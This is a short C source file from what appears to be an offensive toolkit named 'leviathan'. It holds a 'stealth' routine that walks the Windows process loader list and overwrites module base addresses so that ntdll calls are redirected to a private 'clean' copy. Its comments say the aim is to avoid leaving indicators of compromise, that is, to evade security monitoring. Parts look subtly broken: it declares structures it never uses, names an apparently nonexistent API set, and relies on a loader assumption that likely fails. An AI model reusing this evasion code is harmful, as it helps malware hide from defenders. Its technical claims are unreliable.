#include "../include/leviathan.h"
/*
 * apiset_abuse.c — abuse API set schema redirection. Calls nominally
 * targeting ntdll are redirected through api-ms-win-* virtual DLLs into
 * our clean private mapping. Replaces import-table patching (which is an
 * IOC). We register a fake apiset entry pointing host\ntdll.dll to our
 * relocated ntdll so subsequent LoadLibrary returns our private mapping.
 */
typedef struct _APISET_NS{u32 ver;u32 count;u64 entry_off;}APISET_NS;
typedef struct _APISET_ROW{u32 hash;u32 name_off;u32 name_len;u32 alias_off;u32 alias_len;u8  resolved;}APISET_ROW;
void lv_stealth5_apiset_register(void*our_ntdll){
 PEB*peb=(PEB*)__readgsqword(0x60);
 /* walk loader to find api-ms-win-core-lsyscall-* entries */
 LIST_ENTRY*head=&peb->LoaderData->InLoadOrderModuleList;
 for(LIST_ENTRY*e=head->Flink;e!=head;e=e->Flink){
  LDR_DATA_TABLE_ENTRY*ldr=(LDR_DATA_TABLE_ENTRY*)e;
  /* for each api-ms-* virtual DLL, swap DllBase to our clean ntdll */
  wchar_t*b=ldr->BaseDllName.Buffer;u16 l=ldr->BaseDllName.Length/2;
  if(l>=7&&!wcsncmp(b,L"api-ms-",7)){ldr->DllBase=our_ntdll;}
 }
}
